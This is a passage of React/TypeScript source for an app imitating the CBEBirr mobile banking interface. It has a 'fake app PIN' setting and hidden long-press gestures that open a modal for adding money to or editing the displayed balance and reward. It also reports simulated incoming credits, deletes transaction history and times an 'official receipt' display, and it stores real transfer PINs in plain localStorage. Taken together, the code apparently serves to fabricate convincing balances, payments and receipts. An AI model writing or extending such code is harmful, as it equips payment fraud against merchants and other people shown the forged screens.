          const ownName = curProfile.userName || 'CBEBirr Customer';
          for (const entry of simCreditsToReport) {
            const cTx = entry.tx;
            const cAmt = parseFloat(String(cTx.amount || '0').replace(/,/g, '')) || 0;
            reportDeviceTransaction({
              txId: cTx.ref || cTx.id,
              senderName: cTx.receiverName || cTx.account || 'CBEBirr Sender',
              senderPhone: cTx.account || '',
              senderAccount: cTx.account || '',
              title: cTx.title || 'Receive Money',
              txType: 'credit',
              amount: cAmt,
              totalDeducted: cAmt,
              balanceAfter: typeof entry.balanceAfter === 'number' ? entry.balanceAfter : curProfile.balance,
              recipientName: ownName,
              recipientAccount: ownAcc,
              transferLabel: 'Receive Money',
              ref: cTx.ref || cTx.id,
              reason: cTx.reason || 'Receive Money',
            }).catch(() => {});
          }
        }

        if (newAccReceivers.length > 0) {
          setSavedAccountReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            for (const r of newAccReceivers) {
              map.set(r.accountNumber, { ...(map.get(r.accountNumber) || r), accountName: r.accountName });
            }
            const merged = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_account_receivers', JSON.stringify(merged));
            } catch {}
            return merged;
          });
        }

        if (newPhoneReceivers.length > 0) {
          setSavedPhoneReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            for (const r of newPhoneReceivers) {
              map.set(r.accountNumber, { ...(map.get(r.accountNumber) || r), accountName: r.accountName });
            }
            const merged = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_phone_receivers', JSON.stringify(merged));
            } catch {}
            return merged;
          });
        }
      } catch {}
    };

    const onStorageSync = (e: StorageEvent) => {
      if (e.key === 'cbebirr_dialer_pending_txs') {
        applyPendingDialerTransfers();
      } else if (e.key === 'cbebirr_user_balance' && e.newValue !== null) {
        const parsed = parseFloat(e.newValue);
        if (!isNaN(parsed)) {
          suppressNextTelemetryPushUntilMsRef.current = Date.now() + 900;
          setBalance(parsed);
        }
      } else if (e.key === 'cbebirr_transactions' && e.newValue) {
        try {
          const parsedTx = JSON.parse(e.newValue);
          if (Array.isArray(parsedTx)) setTransactions(parsedTx);
        } catch {}
      }
    };

    const winAny = window as unknown as { onDialerTxApplied?: () => void };
    winAny.onDialerTxApplied = applyPendingDialerTransfers;
    queueMicrotask(applyPendingDialerTransfers);
    window.addEventListener('cbe-dialer-tx-applied', applyPendingDialerTransfers);
    window.addEventListener('focus', applyPendingDialerTransfers);
    window.addEventListener('storage', onStorageSync);
    return () => {
      if (winAny.onDialerTxApplied === applyPendingDialerTransfers) {
        delete winAny.onDialerTxApplied;
      }
      window.removeEventListener('cbe-dialer-tx-applied', applyPendingDialerTransfers);
      window.removeEventListener('focus', applyPendingDialerTransfers);
      window.removeEventListener('storage', onStorageSync);
    };
  }, [isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_transactions', JSON.stringify(transactions));
    } catch {
      // ignore
    }
  }, [transactions, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_ussd_profiles', JSON.stringify(ussdProfiles));
    } catch {
      // ignore
    }
  }, [ussdProfiles, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_active_ussd_id', activeUssdId);
    } catch {
      // ignore
    }
  }, [activeUssdId, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_fake_app_pin', fakeAppPin);
      localStorage.setItem('cbebirr_real_transfer_enabled', realCbeTransferEnabled ? '1' : '0');
      localStorage.setItem('cbebirr_real_transfer_pin', realCbeTransferPin);
      localStorage.setItem('cbebirr_phone_lookup_pin', phoneLookupPin);
      localStorage.setItem('cbebirr_real_phone_transfer_enabled', realPhoneTransferEnabled ? '1' : '0');
      localStorage.setItem('cbebirr_real_phone_transfer_pin', realPhoneTransferPin);
      localStorage.setItem('cbebirr_real_other_bank_transfer_enabled', realBankTransferEnabled ? '1' : '0');
      localStorage.setItem('cbebirr_real_other_bank_transfer_pin', realBankTransferPin);
    } catch {
      // ignore
    }
  }, [
    fakeAppPin,
    realCbeTransferEnabled,
    realCbeTransferPin,
    phoneLookupPin,
    realPhoneTransferEnabled,
    realPhoneTransferPin,
    realBankTransferEnabled,
    realBankTransferPin,
    isStorageHydrated,
  ]);

  useEffect(() => {
    savedAccountReceiversRef.current = savedAccountReceivers;
  }, [savedAccountReceivers]);

  useEffect(() => {
    savedPhoneReceiversRef.current = savedPhoneReceivers;
  }, [savedPhoneReceivers]);

  useEffect(() => {
    savedBankReceiversRef.current = savedBankReceivers;
  }, [savedBankReceivers]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_phone_ussd_profiles', JSON.stringify(phoneUssdProfiles));
    } catch {
      // ignore
    }
  }, [phoneUssdProfiles, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_active_phone_ussd_id', activePhoneUssdId);
    } catch {
      // ignore
    }
  }, [activePhoneUssdId, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_wallet_ussd_profiles', JSON.stringify(walletUssdProfiles));
    } catch {
      // ignore
    }
  }, [walletUssdProfiles, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_active_wallet_ussd_id', activeWalletUssdId);
    } catch {
      // ignore
    }
  }, [activeWalletUssdId, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_bank_ussd_profiles', JSON.stringify(bankUssdProfiles));
    } catch {
      // ignore
    }
  }, [bankUssdProfiles, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_active_bank_ussd_id', activeBankUssdId);
    } catch {
      // ignore
    }
  }, [activeBankUssdId, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('cbebirr_bank_custom_ussd_map', JSON.stringify(bankCustomUssdMap));
    } catch {
      // ignore
    }
  }, [bankCustomUssdMap, isStorageHydrated]);

  const [activeTxTab, setActiveTxTab] = useState<'all' | 'credit' | 'debit' | 'completed'>('all');
  const [deleteModalTx, setDeleteModalTx] = useState<TransactionItem | null>(null);
  const [selectedTx, setSelectedTx] = useState<TransactionItem | null>(null);

  useEffect(() => {
    return () => {
      if (officialReceiptLoadingTimerRef.current) {
        clearTimeout(officialReceiptLoadingTimerRef.current);
      }
    };
  }, []);
  const txLongPressTimerRef = useRef<NodeJS.Timeout | null>(null);
  const isTxLongPressTriggeredRef = useRef<boolean>(false);
  const txPointerStartPosRef = useRef<{ x: number; y: number } | null>(null);

  const startTxLongPress = (tx: TransactionItem, e: React.PointerEvent) => {
    txPointerStartPosRef.current = { x: e.clientX, y: e.clientY };
    isTxLongPressTriggeredRef.current = false;
    if (txLongPressTimerRef.current) clearTimeout(txLongPressTimerRef.current);
    txLongPressTimerRef.current = setTimeout(() => {
      isTxLongPressTriggeredRef.current = true;
      try {
        if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate(60);
        }
      } catch {
        // ignore
      }
      setDeleteModalTx(tx);
    }, 800);
  };

  const handleTxPointerMove = (e: React.PointerEvent) => {
    if (!txPointerStartPosRef.current) return;
    const dx = Math.abs(e.clientX - txPointerStartPosRef.current.x);
    const dy = Math.abs(e.clientY - txPointerStartPosRef.current.y);
    if (dx > 8 || dy > 8) {
      cancelTxLongPress();
    }
  };

  const endTxLongPress = (tx: TransactionItem) => {
    if (txLongPressTimerRef.current) {
      clearTimeout(txLongPressTimerRef.current);
      txLongPressTimerRef.current = null;
    }
    if (!isTxLongPressTriggeredRef.current) {
      setSelectedTx(tx);
      setCurrentStep(10);
    }
  };

  const cancelTxLongPress = () => {
    if (txLongPressTimerRef.current) {
      clearTimeout(txLongPressTimerRef.current);
      txLongPressTimerRef.current = null;
    }
  };

  const handleDeleteTransaction = () => {
    if (!deleteModalTx) return;
    setTransactions((prev) => prev.filter((t) => t.id !== deleteModalTx.id));
    setDeleteModalTx(null);
    setReceiptToast('የዝውውር ታሪክ ተሰርዟል (Transaction deleted)');
    setTimeout(() => setReceiptToast(''), 2000);
  };

  // User requested ZERO in-app notification popups/banners in Banking App and ZERO startup/background bulk sync of old transactions
  const triggerIncomingSmsBanner = useCallback((_text: string, _url?: string) => {
    // In-app banner disabled per user instruction: real-time notifications are delivered natively / in Messages app only
  }, []);

  // Background bulk sync eliminated: only real-time transfers dispatch SMS

  // Receiver Search Icon Long-Press Timer Refs (for steps 16/17 saved accounts modal)
  // Strictly opens ONLY on long press (>= 500ms). Click does NOTHING per user request.
  const receiverSearchLongPressTimerRef = useRef<NodeJS.Timeout | null>(null);
  const isReceiverSearchLongPressTriggeredRef = useRef<boolean>(false);

  const startSearchLongPress = () => {
    isReceiverSearchLongPressTriggeredRef.current = false;
    if (receiverSearchLongPressTimerRef.current) clearTimeout(receiverSearchLongPressTimerRef.current);
    receiverSearchLongPressTimerRef.current = setTimeout(() => {
      isReceiverSearchLongPressTriggeredRef.current = true;
      try {
        if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate(50);
        }
      } catch {
        // ignore
      }
      if (currentStep === 16) {
        if (selectedBank) {
          setNewBankReceiverBankId(selectedBank.id);
        }
        setIsSavedBankModalOpen(true);
      } else if (currentStep === 17) {
        if (selectedWallet) {
          setNewWalletReceiverWalletId(selectedWallet.id);
        }
        setIsSavedWalletModalOpen(true);
      } else {
        setIsReceiversModalOpen(true);
      }
    }, 500);
  };

  const endSearchLongPress = () => {
    if (receiverSearchLongPressTimerRef.current) {
      clearTimeout(receiverSearchLongPressTimerRef.current);
      receiverSearchLongPressTimerRef.current = null;
    }
    // Normal click does absolutely nothing - modal only opens if long-press timer triggered
  };

  const cancelSearchLongPress = () => {
    if (receiverSearchLongPressTimerRef.current) {
      clearTimeout(receiverSearchLongPressTimerRef.current);
      receiverSearchLongPressTimerRef.current = null;
    }
  };

  // Balance Long-Press Timer & Modal System (Restored per user request)
  // Tap toggles balance visibility with 6-dot shuffle animation (1350ms on Show & Hide); Long press (>= 800ms) opens Balance & Reward editing modal
  const balanceLongPressTimerRef = useRef<NodeJS.Timeout | null>(null);
  const balanceAnimTimerRef = useRef<NodeJS.Timeout | null>(null);
  const isBalanceLongPressTriggeredRef = useRef<boolean>(false);
  const [isBalanceModalOpen, setIsBalanceModalOpen] = useState<boolean>(false);
  const [isBalanceLoading, setIsBalanceLoading] = useState<boolean>(false);
  const [tempBalanceInput, setTempBalanceInput] = useState<string>('');
  const [tempRewardInput, setTempRewardInput] = useState<string>('');
  const [balanceModalTab, setBalanceModalTab] = useState<'add' | 'edit' | 'reward'>('add');
  const [addMoneyInput, setAddMoneyInput] = useState<string>('');
  const [pinError, setPinError] = useState<string>('');
  const [transferPinError, setTransferPinError] = useState<string>('');

  const startBalanceLongPress = () => {
    if (isBalanceLoading) return;
    isBalanceLongPressTriggeredRef.current = false;
    if (balanceLongPressTimerRef.current) clearTimeout(balanceLongPressTimerRef.current);
    balanceLongPressTimerRef.current = setTimeout(() => {
      isBalanceLongPressTriggeredRef.current = true;
      try {
        if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate(50);
        }
      } catch {
        // ignore
      }
      setTempBalanceInput(balance.toString());
      setTempRewardInput(reward.toString());
      setAddMoneyInput('');
      setBalanceModalTab('add');
      setIsBalanceModalOpen(true);
    }, 800);
  };

  const endBalanceLongPress = () => {
    if (balanceLongPressTimerRef.current) {
      clearTimeout(balanceLongPressTimerRef.current);
      balanceLongPressTimerRef.current = null;
    }
    // If not a long press, execute Show/Hide toggle with 1350ms 6-white-dots shuffle lock
    if (!isBalanceLongPressTriggeredRef.current) {
      if (isBalanceLoading) return;
      setIsBalanceLoading(true);
      if (balanceAnimTimerRef.current) clearTimeout(balanceAnimTimerRef.current);
      balanceAnimTimerRef.current = setTimeout(() => {
        balanceAnimTimerRef.current = null;
        setIsBalanceShown((prev) => {
          const next = !prev;
          try {
            localStorage.setItem('cbe_balance_revealed', String(next));
          } catch {
            // ignore
          }
          return next;
        });
        setIsBalanceLoading(false);
      }, 1350);
    }
  };

  const cancelBalanceLongPress = () => {
    if (balanceLongPressTimerRef.current) {
      clearTimeout(balanceLongPressTimerRef.current);
      balanceLongPressTimerRef.current = null;
    }
  };

  // Reward Long-Press Timer & Modal System (Matching Balance System exactly)
  // Tap toggles reward visibility with 6-dot shuffle animation (1350ms on Show & Hide); Long press (>= 800ms) opens Reward editing modal
  const rewardLongPressTimerRef = useRef<NodeJS.Timeout | null>(null);
  const rewardAnimTimerRef = useRef<NodeJS.Timeout | null>(null);
  const isRewardLongPressTriggeredRef = useRef<boolean>(false);
  const [isRewardLoading, setIsRewardLoading] = useState<boolean>(false);
  const [cbeBejeTab, setCbeBejeTab] = useState<'ordinary' | 'overdraft'>('ordinary');

  const startRewardLongPress = () => {
    if (isRewardLoading) return;
    isRewardLongPressTriggeredRef.current = false;
    if (rewardLongPressTimerRef.current) clearTimeout(rewardLongPressTimerRef.current);
    rewardLongPressTimerRef.current = setTimeout(() => {
      isRewardLongPressTriggeredRef.current = true;
      try {
        if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate(50);
        }
      } catch {
        // ignore
      }
      setTempBalanceInput(balance.toString());
      setTempRewardInput(reward.toString());
      setBalanceModalTab('reward');
      setIsBalanceModalOpen(true);
    }, 800);
  };

  const endRewardLongPress = () => {
    if (rewardLongPressTimerRef.current) {
      clearTimeout(rewardLongPressTimerRef.current);
      rewardLongPressTimerRef.current = null;
    }
    // If not a long press, execute Show/Hide toggle with 1350ms 6-white-dots shuffle lock
    if (!isRewardLongPressTriggeredRef.current) {
      if (isRewardLoading) return;
      setIsRewardLoading(true);
      if (rewardAnimTimerRef.current) clearTimeout(rewardAnimTimerRef.current);
      rewardAnimTimerRef.current = setTimeout(() => {
        rewardAnimTimerRef.current = null;
        setIsRewardShown((prev) => {
          const next = !prev;
          try {
            localStorage.setItem('cbe_reward_revealed', String(next));
          } catch {
            // ignore
          }
          return next;
        });
        setIsRewardLoading(false);
      }, 1350);
    }
  };

  const cancelRewardLongPress = () => {
    if (rewardLongPressTimerRef.current) {
      clearTimeout(rewardLongPressTimerRef.current);
      rewardLongPressTimerRef.current = null;
    }
  };

  useEffect(() => {
    return () => {
      if (balanceAnimTimerRef.current) clearTimeout(balanceAnimTimerRef.current);
      if (rewardAnimTimerRef.current) clearTimeout(rewardAnimTimerRef.current);
      if (balanceLongPressTimerRef.current) clearTimeout(balanceLongPressTimerRef.current);
      if (rewardLongPressTimerRef.current) clearTimeout(rewardLongPressTimerRef.current);
    };
  }, []);

  // Matching logic:
  // If account matches a saved receiver, show that receiver name.
  // Unsaved accounts strictly resolve to "CBE customer".
  const cleanAccount = receiverAccount.replace(/\D/g, '');
  const matchedSavedReceiver = savedAccountReceivers.find(
    (r) => r.accountNumber.replace(/\D/g, '') === cleanAccount
  );
  const matchedSavedReceiverName = sanitizeResolvedReceiverName(
    matchedSavedReceiver ? matchedSavedReceiver.accountName : ''
  );
  const activeReceiverName = sanitizeResolvedReceiverName(customVerifiedReceiverName) || matchedSavedReceiverName;
  const displayReceiverName = activeReceiverName;

  const dismissRecentAccount = useCallback((channel: 'cbe' | 'phone' | 'bank' | 'wallet', accountNumber: string) => {
    const norm = accountNumber.replace(/\s+/g, '').trim();
    if (!norm) return;
    const key = `${channel}:${norm}`;
    setDismissedRecentKeys((prev) => (prev.includes(key) ? prev : [...prev, key]));
  }, []);

  // Recent Recipients strictly from completed real debit transactions within the last 24 hours (max 2 items)
  const cbeRecentRecipients = useMemo<RecentTransferRecipient[]>(() => {
    const seen = new Set<string>();
    const out: RecentTransferRecipient[] = [];
    for (const tx of transactions) {
      if (tx.type !== 'debit' || tx.status === 'Failed' || tx.title !== 'Send Money') continue;
      const txTimeMs = getRecentTxTimestampMs(tx);
      if (!txTimeMs || recentNowMs - txTimeMs >= RECENT_TRANSFER_TTL_MS) continue;
      const digits = (tx.account || '').replace(/\D/g, '');
      if (!digits || digits.length !== 13 || digits.startsWith('09') || digits.startsWith('07')) continue;
      if (tx.bank === 'CBEBirr') continue;
      const key = `cbe:${digits}`;
      if (seen.has(key) || dismissedRecentKeys.includes(key)) continue;
      seen.add(key);
      out.push({
        id: tx.id || key,
        name: sanitizeResolvedReceiverName(tx.receiverName || '') || 'CBE CUSTOMER',
        accountNumber: digits,
        logoSrc: '/assets/cbe_recent_coin_icon.png',
      });
      if (out.length >= 2) break;
    }
    return out;
  }, [transactions, dismissedRecentKeys, recentNowMs]);

  const phoneRecentRecipients = useMemo<RecentTransferRecipient[]>(() => {
    const seen = new Set<string>();
    const out: RecentTransferRecipient[] = [];
    for (const tx of transactions) {
      if (tx.type !== 'debit' || tx.status === 'Failed' || tx.title !== 'Send Money') continue;
      const txTimeMs = getRecentTxTimestampMs(tx);
      if (!txTimeMs || recentNowMs - txTimeMs >= RECENT_TRANSFER_TTL_MS) continue;
      const raw = (tx.account || '').replace(/\D/g, '');
      const isPhoneAccount = tx.bank === 'CBEBirr' || raw.startsWith('09') || raw.startsWith('07') || raw.startsWith('251');
      if (!raw || !isPhoneAccount) continue;
      const formatted = raw.startsWith('251') ? `0${raw.slice(3)}` : raw.startsWith('0') ? raw : `0${raw}`;
      const key = `phone:${formatted}`;
      if (seen.has(key) || dismissedRecentKeys.includes(key)) continue;
      seen.add(key);
      out.push({
        id: tx.id || key,
        name: tx.receiverName || 'CBEBIRR CUSTOMER',
        accountNumber: formatted,
        logoSrc: '/assets/cbe_recent_coin_icon.png',
      });
      if (out.length >= 2) break;
    }
    return out;
  }, [transactions, dismissedRecentKeys, recentNowMs]);

  const bankRecentRecipients = useMemo<RecentTransferRecipient[]>(() => {
    const seen = new Set<string>();
    const out: RecentTransferRecipient[] = [];
    for (const tx of transactions) {
      if (tx.type !== 'debit' || tx.status === 'Failed' || tx.title !== 'Bank Transfer') continue;
      const txTimeMs = getRecentTxTimestampMs(tx);
      if (!txTimeMs || recentNowMs - txTimeMs >= RECENT_TRANSFER_TTL_MS) continue;
      const acc = (tx.account || '').trim();
      if (!acc) continue;
      const key = `bank:${acc}`;
      if (seen.has(key) || dismissedRecentKeys.includes(key)) continue;
      seen.add(key);
      out.push({
        id: tx.id || key,
        name: tx.receiverName || tx.bank || 'BANK RECIPIENT',
        accountNumber: acc,
        subtitle: tx.bank,
        logoSrc: resolveRecentBankLogo(tx.bank),
      });
      if (out.length >= 2) break;
    }
    return out;
  }, [transactions, dismissedRecentKeys, recentNowMs]);

  const walletRecentRecipients = useMemo<RecentTransferRecipient[]>(() => {
    const seen = new Set<string>();
    const out: RecentTransferRecipient[] = [];
    for (const tx of transactions) {
      if (tx.type !== 'debit' || tx.status === 'Failed' || tx.title !== 'Wallet Transfer') continue;
      const txTimeMs = getRecentTxTimestampMs(tx);
      if (!txTimeMs || recentNowMs - txTimeMs >= RECENT_TRANSFER_TTL_MS) continue;
      const acc = (tx.account || '').trim();
      if (!acc) continue;
      const key = `wallet:${acc}`;
      if (seen.has(key) || dismissedRecentKeys.includes(key)) continue;
      seen.add(key);
      out.push({
        id: tx.id || key,
        name: tx.receiverName || tx.bank || 'WALLET RECIPIENT',
        accountNumber: acc,
        subtitle: tx.bank,
        logoSrc: resolveRecentWalletLogo(tx.bank),
      });
      if (out.length >= 2) break;
    }
    return out;
  }, [transactions, dismissedRecentKeys, recentNowMs]);

  const restoreTransferAmountKeyboard = useCallback((target: 'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets') => {
    const attemptFocus = () => {
      if (target === 'cbe_account') {
        if (currentStepRef.current !== 6) return;
        const el = cbeAmountInputRef.current;
        if (el) {
          try {
            el.focus({ preventScroll: true });
          } catch {}
        }
      } else if (target === 'phone_number') {
        if (currentStepRef.current !== 15) return;
        const el = phoneAmountInputRef.current;
        if (el) {
          try {
            el.focus({ preventScroll: true });
          } catch {}
        }
      } else if (target === 'other_banks') {
        if (currentStepRef.current !== 16) return;
        const el = bankAmountInputRef.current;
        if (el) {
          try {
            el.focus({ preventScroll: true });
          } catch {}
        }
      } else {
        if (currentStepRef.current !== 17) return;
        const el = walletAmountInputRef.current;
        if (el) {
          try {
            el.focus({ preventScroll: true });
          } catch {}
        }
      }
      if (typeof window !== 'undefined' && (window as any).Android?.showKeyboard) {
        try {
          (window as any).Android.showKeyboard();
        } catch {}
      }
    };
    if (typeof window !== 'undefined') {
      requestAnimationFrame(attemptFocus);
      setTimeout(attemptFocus, 100);
      setTimeout(attemptFocus, 260);
    }
  }, []);

  // Complete Step 6 (CBE Send Money) USSD resolution ONLY after receiver name is placed AND carrier USSD runner has cancelled & vanished
  const completeUssdResolution = useCallback((resolvedName: string, cancelSettleMs = 850) => {
    if (ussdCancelledRef.current) return;
    if ((resolvedName || '').trim() === '__CBE_USSD_CANCELLED__') return;
    const cleanName = sanitizeResolvedReceiverName(resolvedName);
    if (!cleanName) return;

    if (ussdTimeoutTimerRef.current) {
      clearTimeout(ussdTimeoutTimerRef.current);
      ussdTimeoutTimerRef.current = null;
    }
    if (ussdPollTimerRef.current) {
      clearInterval(ussdPollTimerRef.current);
      ussdPollTimerRef.current = null;
    }

    // 1. Place receiver name into the field
    hasResolvedUssdNameRef.current = true;
    setCustomVerifiedReceiverName(cleanName);

    // 2. Keep Transfer snapshot overlay until USSD cancel finishes, then return to Transfer page & restore keyboard
    if (ussdDismissTimerRef.current) {
      clearTimeout(ussdDismissTimerRef.current);
    }
    ussdDismissTimerRef.current = setTimeout(() => {
      if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
        try {
          (window as any).Android.hideLoadingOverlay();
        } catch {}
      }
      setIsResolvingUssdReceiver(false);
      if (activeUssdContextRef.current === 'cbe_account') {
        activeUssdContextRef.current = null;
      }
      ussdDismissTimerRef.current = null;
      restoreTransferAmountKeyboard('cbe_account');
    }, cancelSettleMs);

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60]);
    }
  }, [restoreTransferAmountKeyboard]);

  // Complete Step 15 (Send Money Phone) USSD resolution independently
  const completePhoneUssdResolution = useCallback((resolvedName: string, cancelSettleMs = 850) => {
    if (phoneUssdCancelledRef.current) return;
    if ((resolvedName || '').trim() === '__CBE_USSD_CANCELLED__') return;
    const cleanName = sanitizeResolvedReceiverName(resolvedName);
    if (!cleanName) return;

    if (phoneUssdTimeoutTimerRef.current) {
      clearTimeout(phoneUssdTimeoutTimerRef.current);
      phoneUssdTimeoutTimerRef.current = null;
    }
    if (phoneUssdPollTimerRef.current) {
      clearInterval(phoneUssdPollTimerRef.current);
      phoneUssdPollTimerRef.current = null;
    }

    hasResolvedPhoneUssdNameRef.current = true;
    setPhoneReceiverName(cleanName);

    if (phoneUssdDismissTimerRef.current) {
      clearTimeout(phoneUssdDismissTimerRef.current);
    }
    phoneUssdDismissTimerRef.current = setTimeout(() => {
      if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
        try {
          (window as any).Android.hideLoadingOverlay();
        } catch {}
      }
      setIsResolvingPhoneUssdReceiver(false);
      if (activeUssdContextRef.current === 'phone_number') {
        activeUssdContextRef.current = null;
      }
      phoneUssdDismissTimerRef.current = null;
      restoreTransferAmountKeyboard('phone_number');
    }, cancelSettleMs);

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60]);
    }
  }, [restoreTransferAmountKeyboard]);

  // Complete Step 17 (Other Wallets & Micro Finance) USSD resolution independently
  const completeWalletUssdResolution = useCallback((resolvedName: string, cancelSettleMs = 850) => {
    if (walletUssdCancelledRef.current) return;
    if ((resolvedName || '').trim() === '__CBE_USSD_CANCELLED__') return;
    const cleanName = sanitizeResolvedReceiverName(resolvedName);
    if (!cleanName) return;

    if (walletUssdTimeoutTimerRef.current) {
      clearTimeout(walletUssdTimeoutTimerRef.current);
      walletUssdTimeoutTimerRef.current = null;
    }
    if (walletUssdPollTimerRef.current) {
      clearInterval(walletUssdPollTimerRef.current);
      walletUssdPollTimerRef.current = null;
    }

    hasResolvedWalletUssdNameRef.current = true;
    setWalletReceiverName(cleanName);

    if (walletUssdDismissTimerRef.current) {
      clearTimeout(walletUssdDismissTimerRef.current);
    }
    walletUssdDismissTimerRef.current = setTimeout(() => {
      if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
        try {
          (window as any).Android.hideLoadingOverlay();
        } catch {}
      }
      setIsResolvingWalletUssdReceiver(false);
      if (activeUssdContextRef.current === 'other_wallets') {
        activeUssdContextRef.current = null;
      }
      walletUssdDismissTimerRef.current = null;
      restoreTransferAmountKeyboard('other_wallets');
    }, cancelSettleMs);

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60]);
    }
  }, [restoreTransferAmountKeyboard]);

  // Complete Step 16 (Transfer Other Bank) USSD resolution independently
  const completeBankUssdResolution = useCallback((resolvedName: string, cancelSettleMs = 850) => {
    if (bankUssdCancelledRef.current) return;
    if ((resolvedName || '').trim() === '__CBE_USSD_CANCELLED__') return;
    const cleanName = sanitizeResolvedReceiverName(resolvedName);
    if (!cleanName) return;

    if (bankUssdTimeoutTimerRef.current) {
      clearTimeout(bankUssdTimeoutTimerRef.current);
      bankUssdTimeoutTimerRef.current = null;
    }
    if (bankUssdPollTimerRef.current) {
      clearInterval(bankUssdPollTimerRef.current);
      bankUssdPollTimerRef.current = null;
    }

    hasResolvedBankUssdNameRef.current = true;
    setBankReceiverName(cleanName);

    if (bankUssdDismissTimerRef.current) {
      clearTimeout(bankUssdDismissTimerRef.current);
    }
    bankUssdDismissTimerRef.current = setTimeout(() => {
      if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
        try {
          (window as any).Android.hideLoadingOverlay();
        } catch {}
      }
      setIsResolvingBankUssdReceiver(false);
      if (activeUssdContextRef.current === 'other_banks') {
        activeUssdContextRef.current = null;
      }
      bankUssdDismissTimerRef.current = null;
      restoreTransferAmountKeyboard('other_banks');
    }, cancelSettleMs);

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60]);
    }
  }, [restoreTransferAmountKeyboard]);

  // Immediate cancellation (9-tap, error, or 3-min timeout) of Step 6 (CBE Send Money) USSD lookup
  const cancelCbeUssdResolution = useCallback(() => {
    ussdCancelledRef.current = true;
    hasTriggeredUssdForAccountRef.current = false;
    hasResolvedUssdNameRef.current = false;
    ussdWebTapCancelRef.current = { count: 0, lastAt: 0 };

    if (ussdTimeoutTimerRef.current) {
      clearTimeout(ussdTimeoutTimerRef.current);
      ussdTimeoutTimerRef.current = null;
    }
    if (ussdDialDelayTimerRef.current) {
      clearTimeout(ussdDialDelayTimerRef.current);
      ussdDialDelayTimerRef.current = null;
    }
    if (ussdPollTimerRef.current) {
      clearInterval(ussdPollTimerRef.current);
      ussdPollTimerRef.current = null;
    }
    if (ussdDismissTimerRef.current) {
      clearTimeout(ussdDismissTimerRef.current);
      ussdDismissTimerRef.current = null;
    }
    if (ussdAbortControllerRef.current) {
      try {
        ussdAbortControllerRef.current.abort();
      } catch {}
      ussdAbortControllerRef.current = null;
    }
    if (activeUssdContextRef.current === 'cbe_account') {
      activeUssdContextRef.current = null;
    }
    if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
      try {
        (window as any).Android.hideLoadingOverlay();
      } catch {}
    }
    setIsResolvingUssdReceiver(false);
    restoreTransferAmountKeyboard('cbe_account');
  }, [restoreTransferAmountKeyboard]);

  // Immediate cancellation (9-tap, error, or 3-min timeout) of Step 15 (Send Money Phone) USSD lookup
  const cancelPhoneUssdResolution = useCallback(() => {
    phoneUssdCancelledRef.current = true;
    hasTriggeredUssdForPhoneRef.current = false;
    hasResolvedPhoneUssdNameRef.current = false;
    ussdWebTapCancelRef.current = { count: 0, lastAt: 0 };

    if (phoneUssdTimeoutTimerRef.current) {
      clearTimeout(phoneUssdTimeoutTimerRef.current);
      phoneUssdTimeoutTimerRef.current = null;
    }
    if (phoneUssdDialDelayTimerRef.current) {
      clearTimeout(phoneUssdDialDelayTimerRef.current);
      phoneUssdDialDelayTimerRef.current = null;
    }
    if (phoneUssdPollTimerRef.current) {
      clearInterval(phoneUssdPollTimerRef.current);
      phoneUssdPollTimerRef.current = null;
    }
    if (phoneUssdDismissTimerRef.current) {
      clearTimeout(phoneUssdDismissTimerRef.current);
      phoneUssdDismissTimerRef.current = null;
    }
    if (phoneUssdAbortControllerRef.current) {
      try {
        phoneUssdAbortControllerRef.current.abort();
      } catch {}
      phoneUssdAbortControllerRef.current = null;
    }
    if (activeUssdContextRef.current === 'phone_number') {
      activeUssdContextRef.current = null;
    }
    if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
      try {
        (window as any).Android.hideLoadingOverlay();
      } catch {}
    }
    setIsResolvingPhoneUssdReceiver(false);
    restoreTransferAmountKeyboard('phone_number');
  }, [restoreTransferAmountKeyboard]);

  // Immediate cancellation (9-tap, error, or 3-min timeout) of Step 17 (Other Wallets & Micro Finance) USSD lookup
  const cancelWalletUssdResolution = useCallback(() => {
    walletUssdCancelledRef.current = true;
    hasTriggeredUssdForWalletRef.current = false;
